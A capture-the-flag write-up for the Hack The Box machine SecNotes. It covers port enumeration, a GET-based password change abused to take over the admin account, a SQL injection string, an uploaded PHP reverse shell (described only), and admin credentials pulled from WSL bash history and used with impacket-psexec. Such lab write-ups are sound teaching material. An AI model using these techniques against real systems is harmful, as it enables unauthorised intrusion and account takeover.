---
title: HTB SecNotes
author: kei5uke
date: 2026-11-02
draft: true
description: Writeup for HTB SecNotes
tags:
  - windows
  - writeup
---

# Enumeration

## Nmap

```bash
PORT     STATE SERVICE      VERSION
80/tcp   open  http         Microsoft IIS httpd 10.0
| http-title: Secure Notes - Login
|_Requested resource was login.php
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
445/tcp  open  microsoft-ds Windows 10 Enterprise 17134 microsoft-ds (workgroup: HTB)
8808/tcp open  http         Microsoft IIS httpd 10.0
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows
Service Info: Host: SECNOTES; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode:
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time:
|   date: 2026-10-25T11:53:43
|_  start_date: N/A
|_clock-skew: mean: 2h20m01s, deviation: 4h02m31s, median: 0s
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
| smb-os-discovery:
|   OS: Windows 10 Enterprise 17134 (Windows 10 Enterprise 6.3)
|   OS CPE: cpe:/o:microsoft:windows_10::-
|   Computer name: SECNOTES
|   NetBIOS computer name: SECNOTES\x00
|   Workgroup: HTB\x00
|_  System time: 2026-10-25T04:53:46-07:00
```

Three services are exposed: a web application on port 80, a second IIS instance on port 8808, and SMB on port 445.

# Services

## SMB (445)

Anonymous access is rejected, so there is nothing to grab here without credentials:

```bash
smbclient -L //10.129.91.155 -U anonymous
Password for [WORKGROUP\anonymous]:
session setup failed: NT_STATUS_LOGON_FAILURE
```

## HTTP (8808)

This is just the default IIS landing page — nothing interesting.

```bash
404      GET       29l       95w     1245c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET      359l     2112w   178556c http://10.129.91.155:8808/iisstart.png
200      GET       32l       54w      696c http://10.129.91.155:8808/
400      GET        6l       26w      324c http://10.129.91.155:8808/error%1F_log
```

## HTTP (80)

This is where the real application lives — a "Secure Notes" app with login, registration, and a notes feature.

```bash
404      GET       29l       95w     1245c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
302      GET        0l        0w        0c http://10.129.91.155/ => login.php
302      GET        0l        0w        0c http://10.129.91.155/logout.php => login.php
302      GET        0l        0w        0c http://10.129.91.155/contact.php => login.php
200      GET       35l       85w     1223c http://10.129.91.155/login.php
200      GET       41l      106w     1569c http://10.129.91.155/register.php
302      GET        0l        0w        0c http://10.129.91.155/home.php => login.php
500      GET       29l       89w     1208c http://10.129.91.155/db.php
500      GET       29l       89w     1208c http://10.129.91.155/auth.php
302      GET        0l        0w        0c http://10.129.91.155/change_pass.php => login.php
```

# Foothold

After registering an account and logging in, the app lets you create notes and send messages to the admin, **tyler@secnotes.htb**.

![[Pasted image 20261025131749.png]]

I tried a few things to get in:

- A SQL injection in the login form: `pass123" where username="tyler" --`
- Registering a username containing PHP code
- Creating a note containing PHP code

The interesting finding is that **`change_pass.php` accepts the new password over GET**, with no CSRF token and no check of the current password:

```
GET /change_pass.php?password=abc123&confirm_password=abc123&submit=submit
```

One of Tyler's notes leaks the credentials for an SMB share:

```bash
\\secnotes.htb\new-site
tyler / 92g!mA8BGjOirkL%OG*&
```

The `new-site` share maps to the web root of the IIS site on port 8808. Since `.php` files there are executed, I uploaded a PHP reverse shell to the share and triggered it over HTTP to get a shell as **tyler**.

# Shell as tyler

![[Screenshot 2026-11-02 at 16.54.03.png]]

The user flag is on Tyler's desktop, along with a suspicious `bash.lnk`:

```bash
PS C:\Users\tyler\Desktop> dir

    Directory: C:\Users\tyler\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        6/22/2018   3:09 AM           1293 bash.lnk
-a----         8/2/2021   3:32 AM           1210 Command Prompt.lnk
-a----        4/11/2018   4:34 PM            407 File Explorer.lnk
-a----        6/21/2018   5:50 PM           1417 Microsoft Edge.lnk
-a----        6/21/2018   9:17 AM           1110 Notepad++.lnk
-ar---        11/1/2026  10:23 PM             34 user.txt
-a----        8/19/2018  10:59 AM           2494 Windows PowerShell.lnk
```

# Privilege Escalation

The `bash.lnk` shortcut points at `bash.exe`, which is a strong hint that the Windows Subsystem for Linux (WSL) is installed. Dumping the shortcut shows it targets `C:\Windows\System32\bash.exe`:

```
C:\Windows\System32\bash.exe
..\..\..\Windows\System32\bash.exe
```

The actual binary lives in the WinSxS store:

```bash
PS C:\Distros\Ubuntu> where.exe /R c:\ bash.exe
c:\Windows\WinSxS\amd64_microsoft-windows-lxss-bash_31bf3856ad364e35_10.0.17134.1_none_251beae725bc7de5\bash.exe
```

Launching it drops into the WSL environment.

![[Screenshot 2026-11-02 at 16.58.31.png]]

Inside WSL, the `.bash_history` file contains the administrator credentials in cleartext — they were used to mount an SMB share in a previous session.

With those credentials, `psexec` gives a shell as **administrator**:

```bash
impacket-psexec secnotes/administrator:'u6!4ZwgwOM#^OBf#Nwnh'@10.129.94.91
```

And the root flag is ours.

![[Screenshot 2026-11-02 at 17.01.06.png]]
